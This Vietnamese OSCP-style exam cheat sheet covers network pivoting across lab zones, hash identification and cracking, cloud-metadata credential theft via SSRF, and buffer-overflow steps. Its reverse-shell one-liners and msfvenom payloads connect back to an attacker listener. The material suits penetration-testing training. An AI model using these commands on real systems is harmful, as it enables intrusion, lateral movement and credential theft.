| `listenport` | Port mở trên Windows (máy Kali kết nối vào) |
| `listenaddress` | IP Windows lắng nghe. `0.0.0.0` = tất cả interface |
| `connectport` | Port đích (máy trong mạng nội bộ) |
| `connectaddress` | IP đích (máy trong mạng nội bộ, tính từ góc nhìn Windows) |

```powershell
# ┌─ CHẠY TRÊN: [TARGET Windows — cần SYSTEM hoặc Administrator] ───────────┐

# Ví dụ: JUMP01 (192.168.1.5) forward port 8080 → DC01 (172.16.1.10) port 80
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.1.10

# Xem tất cả rule đang chạy:
netsh interface portproxy show all
# Output:
# Listen on ipv4:             Connect to ipv4:
# Address         Port        Address         Port
# --------------- ----------  --------------- ----------
# 0.0.0.0         8080        172.16.1.10     80

# Mở firewall cho port đó:
netsh advfirewall firewall add rule name="pivot8080" protocol=TCP dir=in localport=8080 action=allow

# Xóa rule sau khi xong:
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="pivot8080"
# └─────────────────────────────────────────────────────────────────────────┘

# [KALI] Dùng thẳng, không cần proxychains:
curl http://JUMP01_IP:8080         # thực ra đang xem web của DC01:80
gobuster dir -u http://JUMP01_IP:8080 -w /usr/share/wordlists/dirb/common.txt
```

**Khi nào dùng netsh vs Chisel:**
| | netsh portproxy | Chisel |
|---|---|---|
| Cần upload file | Không (built-in) | Có |
| Hỗ trợ SOCKS5 | Không (từng port) | Có |
| Cần quyền | SYSTEM/Admin | User thường được |
| Persistent sau reboot | Có (nếu không xóa) | Không |

---

### Scenario thực tế theo Lab Topology — Zone 0 → 1 → 2

> Đây là topology lab thầy cho. Làm theo thứ tự này trong thi:

```
Kali (tun0) ──Zone 0──► 4 Linux machines (Zone 1) ──► JUMP01 Windows (Zone 2) ──► DC01 (Zone 3)
              10.10.x.x                                  192.168.x.x                 172.16.x.x
```

#### Giai đoạn 1: Pwn máy Linux Zone 1 + tìm dual-homed

```bash
# [KALI] Scan Zone 1 trước
nmap -p- --min-rate 5000 -Pn 10.10.10.0/24 -oN zone1_scan.txt

# Lần lượt exploit 4 Linux machines
# → Sau khi vào được machine nào có 2 card mạng → đó là PIVOT1

# [PIVOT1 Linux] Kiểm tra card mạng — ĐÂY LÀ BƯỚC QUAN TRỌNG NHẤT
ip a
# → eth0: 10.10.10.5/24   ← Zone 1
# → eth1: 192.168.1.10/24  ← Zone 2! → đây là PIVOT1 để sang JUMP01

ifconfig
route -n
# → thấy 192.168.1.0/24 ← subnet Zone 2
```

#### Giai đoạn 2: Pivot từ Zone 1 → Zone 2 (JUMP01)

**Cách A: Chisel (nếu PIVOT1 có internet/reach Kali)**
```bash
# [KALI] Start Chisel server
./chisel server -p 8989 --reverse --socks5

# [PIVOT1 Linux] Connect về Kali
/tmp/chisel client 10.10.10.KALI:8989 R:1080:socks

# proxychains.conf: socks5 127.0.0.1 1080

# [KALI] Scan Zone 2
proxychains nmap -sT -Pn --open -p 22,80,445,3389,5985 192.168.1.0/24
# → 192.168.1.20 (JUMP01 Windows): 445, 3389, 5985 open
```

**Cách B: SSH -D (nếu đã SSH được vào PIVOT1)**
```bash
# [KALI] Dynamic SOCKS proxy qua PIVOT1
ssh -N -f -D 1080 user@10.10.10.PIVOT1

# proxychains.conf: socks5 127.0.0.1 1080

# [KALI] Scan Zone 2 qua proxy
proxychains nmap -sT -Pn --open -p 445,3389,5985 192.168.1.0/24
```

**Cách C: Ligolo-ng (ổn định nhất cho multi-target)**
```bash
# [KALI] Ligolo server + setup TUN
sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up
sudo ./proxy -selfcert -laddr 0.0.0.0:443

# [PIVOT1] Agent connect
./agent -connect 10.10.10.KALI:443 -ignore-cert

# [KALI console] session → ifconfig → start
# [KALI] Route Zone 2
sudo ip route add 192.168.1.0/24 dev ligolo

# Dùng thẳng không cần proxychains:
nmap -sS -p- 192.168.1.20   # JUMP01
```

#### Giai đoạn 3: Vào JUMP01 (Windows — Zone 2)

```bash
# [KALI] Từ creds tìm được ở Zone 1 → thử vào JUMP01
proxychains evil-winrm -i 192.168.1.20 -u Administrator -p 'Password123'
# hoặc:
proxychains netexec smb 192.168.1.20 -u Administrator -p 'Password123'
# → (Pwn3d!)

# [KALI] RDP nếu muốn GUI
proxychains xfreerdp /v:192.168.1.20 /u:Administrator /p:'Password123' /cert-ignore

# [JUMP01] Kiểm tra card mạng thứ 2
ipconfig /all
# → Ethernet 0: 192.168.1.20   ← Zone 2
# → Ethernet 1: 172.16.1.10    ← Zone 3! → pivot tiếp vào DC01
```

#### Giai đoạn 4: Pivot từ Zone 2 (JUMP01) → Zone 3 (DC01)

**JUMP01 là Windows — không upload Chisel được → dùng netsh:**
```powershell
# [JUMP01] Forward port DC01 về JUMP01 để Kali dùng
# Ví dụ: forward SMB (445) của DC01 (172.16.1.5) ra cổng 44500 trên JUMP01
netsh interface portproxy add v4tov4 listenport=44500 listenaddress=0.0.0.0 connectport=445 connectaddress=172.16.1.5
netsh interface portproxy add v4tov4 listenport=38900 listenaddress=0.0.0.0 connectport=389 connectaddress=172.16.1.5
netsh interface portproxy add v4tov4 listenport=59850 listenaddress=0.0.0.0 connectport=5985 connectaddress=172.16.1.5

netsh advfirewall firewall add rule name="pivot_dc" protocol=TCP dir=in localport=44500,38900,59850 action=allow

# Kiểm tra:
netsh interface portproxy show all

# [KALI] Dùng thẳng qua JUMP01 IP (đã qua Chisel/Ligolo rồi)
proxychains netexec smb 192.168.1.20:44500 -u Administrator -p pass
proxychains evil-winrm -i 192.168.1.20 -p 59850 ...
```

**Hoặc JUMP01 upload được Chisel → 2-hop Chisel:**
```bash
# Tiếp theo Giai đoạn 2 Cách A — PIVOT1 đã kết nối Kali
# Lúc này Kali thấy JUMP01 qua proxychains

# [JUMP01 Windows] Download và chạy Chisel client
# (Download qua evil-winrm upload hoặc certutil)
C:\temp\chisel.exe client 10.10.10.KALI:8989 R:1081:socks

# proxychains.conf thêm layer 2:
# socks5 127.0.0.1 1080   ← layer 1 (đến PIVOT1)
# socks5 127.0.0.1 1081   ← layer 2 (đến JUMP01)

# [KALI] Scan Zone 3 (DC01)
proxychains nmap -sT -Pn -p 88,389,445,636,3268 172.16.1.0/24
# → 172.16.1.5 DC01: 88(Kerberos), 389(LDAP), 445(SMB) open → đây là DC!

# [KALI] AD Attacks
proxychains bloodhound-python -u user -p pass -ns 172.16.1.5 -d corp.local -c All
proxychains impacket-GetUserSPNs corp.local/user:pass -dc-ip 172.16.1.5 -request
proxychains netexec smb 172.16.1.5 -u Administrator -p pass
```

> **Checklist khi vào được máy mới:**
> 1. `ip a` / `ipconfig /all` → tìm card mạng thứ 2
> 2. Thấy subnet mới → đặt pivot NGAY trước khi làm gì khác
> 3. Scan subnet mới qua tunnel vừa tạo
> 4. Thêm vào `/etc/hosts`: `IP hostname.corp.local`

---

## 🔐 PASSWORD CRACKING

> **Quy trình:** Thu thập hash → Nhận dạng loại → Chuẩn bị file đúng định dạng → Crack.
> Sai định dạng file = không bao giờ crack được dù đúng wordlist và đúng mode!

**Hashcat vs John — khi nào dùng cái nào:**
| | Hashcat | John the Ripper |
|---|---|---|
| Tốc độ | Nhanh hơn (GPU) | Chậm hơn (CPU) |
| Tự nhận dạng hash | Không (phải chỉ `-m`) | Có (auto-detect) |
| File cracking (zip/ssh/keepass) | Không trực tiếp | Có (`*2john` tools) |
| Rules | `/usr/share/hashcat/rules/` | Built-in + `--rules` |
| Dùng khi | Hash thẳng (NTLM, shadow...) | File có password bảo vệ |

---

### Nhận dạng loại hash

> **Nhìn dấu hiệu trước** — nhanh hơn chạy tool.

| Dấu hiệu hash (ví dụ thực tế) | Loại | hashcat `-m` | john `--format` |
|---|---|---|---|
| `aad3b435b51404eeaad3b435b51404ee` (32 hex, không prefix) | **NTLM** (Windows local) | `1000` | `nt` |
| `Administrator::CORP:aad3b435...:...` | **NTLMv1** (Responder) | `5500` | `netntlm` |
| `jsmith::CORP:1122334455667788:...` (dài hơn, có timestamp) | **NTLMv2** (Responder) | `5600` | `netntlmv2` |
| `$1$salt$...` | md5crypt (Linux) | `500` | `md5crypt` |
| `$2y$10$...` hoặc `$2a$10$...` | bcrypt | `3200` | `bcrypt` |
| `$5$salt$...` | sha256crypt (Linux) | `7400` | `sha256crypt` |
| `$6$salt$...` | **sha512crypt** (Linux /etc/shadow) | `1800` | `sha512crypt` |
| `$krb5tgs$23$*user*DOMAIN*SPN*...` | **Kerberoast TGS** | `13100` | `krb5tgs` |
| `$krb5asrep$23$user@DOMAIN:...` | **AS-REP Roast** | `18200` | `krb5asrep` |
| `$keepass$2*31000*256*...` | KeePass | `13400` | `keepass` |
| `$ANSIBLE_VAULT;1.1;AES256...` | Ansible Vault | `16900` | _(dùng hashcat)_ |
| `$zip2$*...` hoặc `$pkzip$...` | ZIP | `13600` / `17200` | `zip` |
| `$7z$...` | 7-Zip | `11600` | `7z` |
| `$RAKPasdf...` | IPMI | `7300` | _(dùng hashcat)_ |
| `$apr1$...` | Apache MD5 (.htpasswd) | `1600` | `md5crypt-long` |

```bash
# [KALI] Nếu không nhận ra dấu hiệu:
hash-identifier 'PASTE_HASH_ĐÂY'
hashid 'PASTE_HASH_ĐÂY'
# → Sẽ gợi ý loại hash + mode hashcat

# hashcat tự gợi ý mode:
hashcat 'PASTE_HASH_ĐÂY'   # không có -m → liệt kê mode có thể phù hợp
```

---

### Giải phẫu hash — cấu trúc từng loại

> Hiểu cấu trúc hash → không nhầm loại → không crack sai mode.

#### NTLM (Windows)
```
8846f7eaee8fb117ad06bdd830b7586c
└─────────────────────────────────┘
  32 hex chars — KHÔNG prefix, KHÔNG salt
  Thuần túy: MD4(UTF-16LE(password))
  → Crack CỰC NHANH vì không có salt!
```

#### NTLMv2 (từ Responder)
```
jsmith    ::   CORP    : a1b2c3d4e5f6a7b8  : aabbcc1122...  : 0101000000...
└──────┘       └────┘   └────────────────┘   └───────────┘   └─────────────┘
 username      domain    NTLM challenge       HMAC-MD5         blob (timestamp
                          (8 bytes hex)        response         + clientnonce)
→ Copy NGUYÊN DÒNg từ Responder log! Không cắt bớt.
```

#### sha512crypt — Linux /etc/shadow
```
$6$    rounds=5000$    saltsalt    $longhash86chars...
└──┘   └──────────┘    └───────┘   └────────────────┘
 $6$   số vòng lặp     salt        86 ký tự base64
 (sha-512) (optional,  (tối đa     (hash thực)
           default=5000) 16 chars)
→ CẢNH BÁO: Rất chậm! Không crack trong thi — tìm cách khác (SSH key, sudo, etc.)
```

#### bcrypt — PHP/web apps
```
$2y$    12    $SomeSaltHere22chars..    HashRest31chars.
└───┘   └──┘   └──────────────────────┘ └───────────────┘
 $2y$   cost   22 ký tự base64 (salt)   31 ký tự (hash)
 PHP    factor = 2^12 = 4096 vòng
 bcrypt (12-14 phổ biến; 14 = 2^14 = 16384 vòng → chậm hơn)
→ CẢNH BÁO: Cực chậm ngay cả với GPU. Chỉ crack nếu password đơn giản.
```

#### Kerberoast TGS-REP
```
$krb5tgs$23$   *svc_sql$   CORP.LOCAL$   corp.local/svc_sql*   $enc1   $enc2
└───────────┘   └───────┘   └──────────┘  └──────────────────┘
 loại=TGS       username    realm          SPN (service/host)   encrypted data
 23 = RC4                                                        (2 phần)
→ hashcat -m 13100. User account có SPN đăng ký.
```

#### AS-REP Roast (không có SPN)
```
$krb5asrep$23$   jsmith   @CORP.LOCAL   :enc_data...
└────────────┘   └─────┘   └──────────┘
 loại=ASREP      username   realm        encrypted với user hash
 23 = RC4        (không có SPN — đây là khác biệt với Kerberoast)
→ hashcat -m 18200. User phải bật "Do not require Kerberos preauthentication".
```

#### KeePass (.kdbx)
```
$keepass$2  *31000  *0   *seed32hex...  *enc_data...
└─────────┘  └────┘  └┘
 KeePass2    rounds  seed_len  → cao = chậm = cần time
→ keepass2john db.kdbx → ra "db:$keepass$..."
  Phải bỏ prefix "db:" trước khi crack bằng hashcat!
  sed 's/^[^:]*://' keepass.hash > keepass_clean.hash
```

**Nhớ nhanh: phân biệt Kerberoast vs AS-REP:**
- `$krb5tgs$` = Kerberoast → **mode 13100** (có TGS = service)
- `$krb5asrep$` = AS-REP → **mode 18200** (có asrep = user)
- Nhớ: `tgs` < `asrep` alphabetically → 13100 < 18200

---

### Định dạng file chuẩn cho từng loại hash

> **Quy tắc quan trọng:** hashcat chỉ cần hash thuần. john chấp nhận `username:hash` hoặc hash thuần (tùy loại).

#### NTLM (Windows — từ SAM/secretsdump)

```
# Format: chỉ cần 32 hex (hash thuần) — KHÔNG cần prefix hay username
# Ví dụ thực tế sau khi dump SAM:
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
#                                                     ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
#                                                     Đây là NTLM hash — lấy phần này

# Tạo file ntlm.txt:
echo "8846f7eaee8fb117ad06bdd830b7586c" > ntlm.txt

# Hoặc nhiều hash (mỗi hash 1 dòng):
cat ntlm.txt
# 8846f7eaee8fb117ad06bdd830b7586c
# 32ed87bdb5fdc5e9cba88547376818d4
# aad3b435b51404eeaad3b435b51404ee   ← hash rỗng = blank password!

hashcat -m 1000 ntlm.txt rockyou.txt
# hoặc:
john --format=nt --wordlist=rockyou.txt ntlm.txt
```

#### NetNTLMv2 (từ Responder)

```
# Format: TẤT CẢ — copy nguyên dòng từ Responder log
# Responder tự lưu vào: /usr/share/responder/logs/SMB-NTLMv2-*.txt

# Ví dụ 1 dòng từ Responder:
# jsmith::CORP:1122334455667788:AABBCCDD...:0101000000000000...
# ^^^^^^^^ dài khoảng 200+ ký tự, copy nguyên

# File ntlmv2.txt — copy NGUYÊN DÒNG, không cắt bớt:
cat /usr/share/responder/logs/SMB-NTLMv2-SSP-192.168.1.100.txt

hashcat -m 5600 ntlmv2.txt rockyou.txt
# hoặc:
john --format=netntlmv2 --wordlist=rockyou.txt ntlmv2.txt
```

#### Linux /etc/shadow (sha512crypt)

```
# /etc/shadow format đầy đủ:
# username:$6$salt$hash:...
# john chấp nhận dòng đầy đủ
# hashcat cần chỉ phần $6$salt$hash

# Nếu có /etc/passwd và /etc/shadow:
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=rockyou.txt combined.txt           # john dùng combined
hashcat -m 1800 combined.txt rockyou.txt           # hashcat cũng dùng được

# Chỉ có hash $6$...:
echo '$6$salt$hashvalue...' > shadow.txt           # dùng single quote!
hashcat -m 1800 shadow.txt rockyou.txt
```

#### Kerberoast (TGS hash)

```
# impacket-GetUserSPNs output thẳng vào file:
impacket-GetUserSPNs corp.local/user:pass -dc-ip DC_IP -request -outputfile kerb.txt

# Kiểm tra format:
cat kerb.txt
# $krb5tgs$23$*svc_mssql$CORP.LOCAL$MSSQLSvc/db01.corp.local*$AABBCC...

# Crack thẳng:
hashcat -m 13100 kerb.txt rockyou.txt
john --format=krb5tgs --wordlist=rockyou.txt kerb.txt
```

#### AS-REP Roast

```
impacket-GetNPUsers corp.local/ -dc-ip DC_IP -no-pass -usersfile users.txt -format hashcat -outputfile asrep.txt

# Format trong file:
# $krb5asrep$23$jsmith@CORP.LOCAL:AABBCC...

hashcat -m 18200 asrep.txt rockyou.txt
john --format=krb5asrep --wordlist=rockyou.txt asrep.txt
```

---

### Hashcat — Chi tiết

**Flags đầy đủ:**
```
hashcat -m MODE -a ATTACK hash.txt wordlist.txt [options]
```

| Flag | Ý nghĩa |
|---|---|
| `-m MODE` | Hash mode (xem bảng nhận dạng trên) |
| `-a 0` | Dictionary attack — dùng wordlist |
| `-a 3` | Brute force — mask attack |
| `-r rules` | Rules file — tạo biến thể từ wordlist |
| `--show` | Hiện hash đã crack (không crack lại) |
| `--force` | Bỏ qua warning (cần trong VM không có GPU) |
| `-O` | Optimized kernel — nhanh hơn, giới hạn max 32 char |
| `--status` | In tiến độ định kỳ |
| `-w 3` | Workload profile 3 = High (mặc định 2 = Default) |
| `-o cracked.txt` | Lưu kết quả ra file |
| `--potfile-path x.pot` | Dùng pot file riêng (tránh conflict khi crack nhiều job) |

**Brute force charset (`-a 3`):**

| Ký hiệu | Charset |
|---|---|
| `?l` | lowercase: `abcdefghijklmnopqrstuvwxyz` |
| `?u` | uppercase: `ABCDEFGHIJKLMNOPQRSTUVWXYZ` |
| `?d` | digits: `0123456789` |
| `?s` | special: `!@#$%^&*()...` |
| `?a` | all: `?l?u?d?s` kết hợp |

```bash
# [KALI] Dictionary attack (phổ biến nhất trong OSCP):
hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt

# Dictionary + rules (tăng tỷ lệ crack nhiều):
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule

# Brute force (khi biết độ dài/pattern):
hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?d?d?d?d   # Abc1234 (8 char)
hashcat -m 1000 -a 3 ntlm.txt ?a?a?a?a?a?a        # 6 ký tự bất kỳ

# Xem kết quả đã crack:
hashcat -m 1000 ntlm.txt --show
# → 8846f7eaee8fb117ad06bdd830b7586c:password

# Nếu VM không có GPU → bắt buộc thêm --force:
hashcat -m 1000 ntlm.txt rockyou.txt --force
```

---

### John the Ripper — Chi tiết

**Flags đầy đủ:**
```
john [options] hashfile
```

| Flag | Ý nghĩa |
|---|---|
| `--wordlist=FILE` | Wordlist để crack |
| `--format=FORMAT` | Chỉ định loại hash. Nếu không chỉ → auto-detect (đôi khi sai) |
| `--rules` | Bật built-in rules (biến thể wordlist) |
| `--rules=Jumbo` | Rules mạnh hơn từ JohnJumbo |
| `--show` | Hiện hash đã crack trong pot file |
| `--pot=FILE` | Dùng pot file riêng |
| `--session=NAME` | Đặt tên session (dùng khi crack nhiều job song song) |
| `--restore=NAME` | Tiếp tục session đã bị interrupt |

**Formats hay dùng (`--format`):**

| `--format` value | Dùng cho |
|---|---|
| `nt` | NTLM Windows hash |
| `netntlmv2` | NTLMv2 từ Responder |
| `sha512crypt` | Linux /etc/shadow `$6$` |
| `sha256crypt` | Linux /etc/shadow `$5$` |
| `md5crypt` | Linux /etc/shadow `$1$` |
| `bcrypt` | bcrypt `$2y$` / `$2a$` |
| `krb5tgs` | Kerberoast |
| `krb5asrep` | AS-REP Roast |
| `ssh` | SSH private key (từ ssh2john) |
| `zip` | ZIP (từ zip2john) |
| `keepass` | KeePass (từ keepass2john) |

```bash
# [KALI] John cơ bản:
john --wordlist=rockyou.txt hash.txt              # auto-detect format
john --format=nt --wordlist=rockyou.txt ntlm.txt  # chỉ định format

# Xem kết quả:
john --show hash.txt
john --show --format=nt ntlm.txt    # cần --format nếu dùng khi crack

# Tiếp tục crack bị interrupt:
john --restore=session1

# Pot file: john lưu kết quả tại ~/.john/john.pot
cat ~/.john/john.pot
# → hash:plaintext (mỗi dòng 1 cặp)
```

---

### File Password Cracking — Cần extract hash trước

> **Quy trình:** File bảo vệ bằng password → `*2john` tool extract hash → crack bằng john/hashcat.

| File | Extract tool | john format | hashcat `-m` |
|---|---|---|---|
| SSH private key (`id_rsa`) | `ssh2john` | `ssh` | _(dùng john)_ |
| KeePass `.kdbx` | `keepass2john` | `keepass` | `13400` |
| ZIP | `zip2john` | `zip` | `13600` |
| RAR | `rar2john` | `rar` | `13000` |
| 7-Zip `.7z` | `7z2john` | `7z` | `11600` |
| Ansible Vault | `ansible2john` | _(dùng hashcat)_ | `16900` |
| PDF | `pdf2john` | `pdf` | `10500` |
| Office .docx/.xlsx | `office2john` | `office` | `9600` |

```bash
# ─── SSH Private Key ───
ssh2john id_rsa > id_rsa.hash
cat id_rsa.hash
# id_rsa:$sshng$0$8$AABBCCDD...$...  ← format của john
john --wordlist=rockyou.txt id_rsa.hash
john --show id_rsa.hash
# → id_rsa:rockyou   ← passphrase là "rockyou"

# Dùng key sau khi biết passphrase:
ssh -i id_rsa user@IP   # nhập passphrase khi hỏi

# ─── KeePass .kdbx ───
keepass2john database.kdbx > keepass.hash
cat keepass.hash
# database:$keepass$2*31000*256*AABB...*CCDD...
# ⚠️ Có thể có "database:" prefix — hashcat cần bỏ prefix này!
# Fix cho hashcat:
sed 's/^[^:]*://' keepass.hash > keepass_hashcat.hash
hashcat -m 13400 keepass_hashcat.hash rockyou.txt
# john dùng thẳng (giữ prefix):
john --wordlist=rockyou.txt keepass.hash

# ─── ZIP ───
zip2john protected.zip > zip.hash
cat zip.hash
# protected.zip/secret.txt:$pkzip$1*2*2*...*$/pkzip$:secret.txt:protected.zip
# ⚠️ hashcat cần bỏ phần "filename:" và ":filename:zipfile" ở đầu và cuối!
# Cách dễ: dùng john thẳng:
john --wordlist=rockyou.txt zip.hash
john --show zip.hash
# → protected.zip/secret.txt:password123   ← password là "password123"

# ─── RAR ───
rar2john protected.rar > rar.hash
john --wordlist=rockyou.txt rar.hash

# ─── Ansible Vault ───
ansible2john vault_file > vault.hash
# hoặc: cat vault_file | sed 's/\n//' > vault_raw.txt (xử lý multiline)
john --wordlist=rockyou.txt vault.hash
# hashcat (nếu john không crack):
hashcat -m 16900 vault.hash rockyou.txt --force

# ─── Linux /etc/shadow ───
# Lấy từ target:
cat /etc/shadow  # cần root
# root:$6$salt$hash:...:...:...:...:...:...
# www-data:!:...:...:...:...:...:...   ← dấu ! = không có password / locked

# Kết hợp passwd + shadow:
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=rockyou.txt combined.txt
hashcat -m 1800 combined.txt rockyou.txt   # $6$ là mode 1800

# Chỉ muốn crack 1 user:
grep "^root:" /etc/shadow | cut -d: -f2 > root_hash.txt
# → $6$saltsalt$hashvalue...
hashcat -m 1800 root_hash.txt rockyou.txt
```

---

### Rules — Tăng tỷ lệ crack

> Khi wordlist thẳng không crack được → dùng rules để tạo biến thể.

```bash
# [KALI] Các rules hay dùng:
# best64.rule — 64 biến thể phổ biến (Password → Password1, p@ssword, PASSWORD123...)
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# rockyou-30000.rule — mạnh hơn nhưng chậm hơn
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule

# Kết hợp nhiều wordlist + rules:
hashcat -m 1000 ntlm.txt rockyou.txt /usr/share/wordlists/seclists/Passwords/Common-Credentials/10k-most-common.txt -r /usr/share/hashcat/rules/best64.rule

# john rules:
john --wordlist=rockyou.txt --rules hash.txt
john --wordlist=rockyou.txt --rules=Jumbo hash.txt  # rules mạnh hơn

# Tạo wordlist tùy chỉnh từ website (cewl):
cewl http://target.com -d 3 -m 5 -w cewl_words.txt
# → thêm rules để tạo biến thể:
hashcat --stdout cewl_words.txt -r /usr/share/hashcat/rules/best64.rule > cewl_rules.txt
# Crack:
hashcat -m 1000 ntlm.txt cewl_rules.txt
```

---

### Lỗi hay gặp khi crack hash

| Lỗi | Nguyên nhân | Cách fix |
|---|---|---|
| Crack mãi không ra, speed = 0 | `--force` thiếu khi VM không có GPU | Thêm `--force` |
| `No hashes loaded` | File hash trống hoặc sai format | Kiểm tra `cat hash.txt`, copy lại hash |
| `Separator unmatched` | Hash có prefix thừa (vd: `user:hash`, hashcat chỉ muốn `hash`) | `cut -d: -f2 hash.txt > clean.txt` |
| john không crack ra kết quả | Auto-detect sai format | Chỉ định `--format=` |
| `Token length exception` | Hash bị cắt bớt khi copy | Copy nguyên hash, không được thiếu ký tự |
| Kerberoast crack fail | Dùng `-m 13100` nhưng hash là `$krb5asrep$` | AS-REP dùng `-m 18200` |
| ZIP hash không vào hashcat | zip2john output có prefix `filename:` | Dùng john thẳng hoặc bỏ prefix |
| KeePass hash lỗi hashcat | keepass2john output có `database:` prefix | `sed 's/^[^:]*://' keepass.hash` |

---

## 🌐 REVERSE SHELL

> Reverse shell: target kết nối ngược về Kali → Kali nhận shell của target. Dùng vì target thường không nhận inbound connection từ Kali.

```bash
# Listener: Kali chờ connection đến
# rlwrap thêm readline support: arrow keys, Ctrl+A/E, history trong shell
rlwrap nc -lvnp 4444

# Bash reverse shell — đơn giản, work trên hầu hết Linux
bash -c 'bash -i >& /dev/tcp/KALI/4444 0>&1'

# Python — dùng khi bash không available hoặc bị filter
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("KALI",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# PowerShell — Windows
powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object System.Net.Sockets.TCPClient('KALI',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$e=([text.encoding]::ASCII).GetBytes($r2);$s.Write($e,0,$e.Length)}"

# msfvenom: tạo file binary chứa shellcode, upload lên target rồi chạy
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o shell.exe

# Upgrade shell: từ dumb shell (không có arrow keys, Ctrl+C kill shell) → PTY đầy đủ
python3 -c 'import pty; pty.spawn("/bin/bash")'   # spawn PTY
# Ctrl+Z (background shell)
stty raw -echo   # raw mode: gửi keypress thẳng, không echo lại
fg               # foreground shell lại
export TERM=xterm   # enable clear, tab completion

# Socat — shell ổn định nhất, full PTY ngay lập tức (nếu socat có trên target)
# [KALI] Listener với PTY đầy đủ:
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# [TARGET Linux] Gửi fully interactive shell về:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:KALI:4444

# Nếu không có socat: mkfifo shell ổn định hơn bash/nc thuần
mkfifo /tmp/f; nc KALI 4444 < /tmp/f | /bin/bash > /tmp/f 2>&1; rm /tmp/f

# Windows ConPTY shell (nếu nc.exe không ổn định):
# [KALI] Dùng Nishang hoặc:
rlwrap nc -lvnp 4444   # rlwrap thêm readline cho Windows shell
```

---

## ☁️ CLOUD METADATA

> Nếu tìm được SSRF hay chạy được code trên cloud instance → gọi metadata endpoint để lấy IAM credentials của instance.

```bash
# AWS IMDSv1 — không cần auth, chỉ accessible từ trong instance (169.254.169.254 là link-local)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/   # lấy tên IAM role
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME  # lấy temp keys
# → AccessKeyId + SecretAccessKey + Token → dùng với "aws configure"
curl http://169.254.169.254/latest/user-data/   # script khởi động, hay chứa credentials

# Azure: cần header Metadata:true
curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# GCP: cần header Metadata-Flavor: Google
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# SSRF: app bị lỗi SSRF → dùng server làm proxy để gọi metadata endpoint
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

---

## 💣 BUFFER OVERFLOW (x86)

> Ghi vào bộ nhớ nhiều hơn buffer chứa được → ghi đè EIP (instruction pointer) → redirect execution sang shellcode của mình.

```bash
# Bước 1: Tạo cyclic pattern — mỗi 4 byte unique, gửi vào program để crash
# → xem EIP = chuỗi nào trong pattern → biết offset
msf-pattern_create -l 2000

# Bước 2: Từ giá trị EIP khi crash, tính offset chính xác
msf-pattern_offset -q EIP_VALUE   # → "Exact match at offset 524"

# Bước 3: Kiểm soát EIP — ghi B*4 vào đúng vị trí EIP
# → debugger hiện EIP = 0x42424242 = xác nhận kiểm soát được
# payload = b"A" * 524 + b"B" * 4

# Bước 4: Tìm địa chỉ JMP ESP trong binary — cần để redirect về stack chứa shellcode
# JMP ESP = opcode FF E4
objdump -d binary | grep -i "ff e4"

# Bước 5: Tạo shellcode, loại bad char (thường \x00 null byte — cắt string)
msfvenom -p linux/x86/shell_reverse_tcp LHOST=KALI LPORT=4444 -b "\x00" -f python
msfvenom -p windows/shell_reverse_tcp  LHOST=KALI LPORT=4444 -b "\x00" -f python

# Bước 6: Ghép lại
# A*OFFSET = fill đến EIP | JMP_ESP_LE = nhảy về stack | NOP*16 = landing zone | shellcode
# payload = b"A" * OFFSET + JMP_ESP_ADDR_LE + b"\x90" * 16 + shellcode
```

---

## 🧠 MINDSET & TIME MANAGEMENT

> **Quy tắc 20-30 phút:** Nếu không tiến triển sau 20-30 phút → ghi lại trạng thái → chuyển máy khác. Quay lại sau với fresh eyes.

```
TRÌNH TỰ TƯ DUY MỖI MÁY:
1. ENUMERATE FIRST, EXPLOIT LATER — không skip bước enum
2. Tìm hết tất cả ports/services trước khi exploit bất kỳ cái nào
3. Research CVE/exploit TRƯỚC KHI chạy — hiểu exploit làm gì, không chạy blind
4. 1 exploit fail → thử exploit khác, không stuck với 1 vector
5. Stuck > 20 phút → checklist lại từ đầu, có thể đã bỏ sót gì

TIME BOX (5h = 300 phút):
- 15 min/máy: initial recon + tìm attack surface
- 30-45 min: exploit + get shell
- 20-30 min: privesc
- 15 min: post-exploit + document

THỨ TỰ TẤN CÔNG:
1. Vùng 1 (WEB01/MAIL01/VPN01/CODE01): scan tất cả → chọn máy dễ nhất trước
2. Identify chain: con nào cần crack trước → làm theo đúng thứ tự
3. Vùng 2 (JUMP01 Windows): pivot từ Vùng 1
4. Vùng 3 (DC01): pivot từ JUMP01, AD attacks

METASPLOIT RULE (OSCP exam): chỉ được dùng Metasploit exploit 1 lần duy nhất
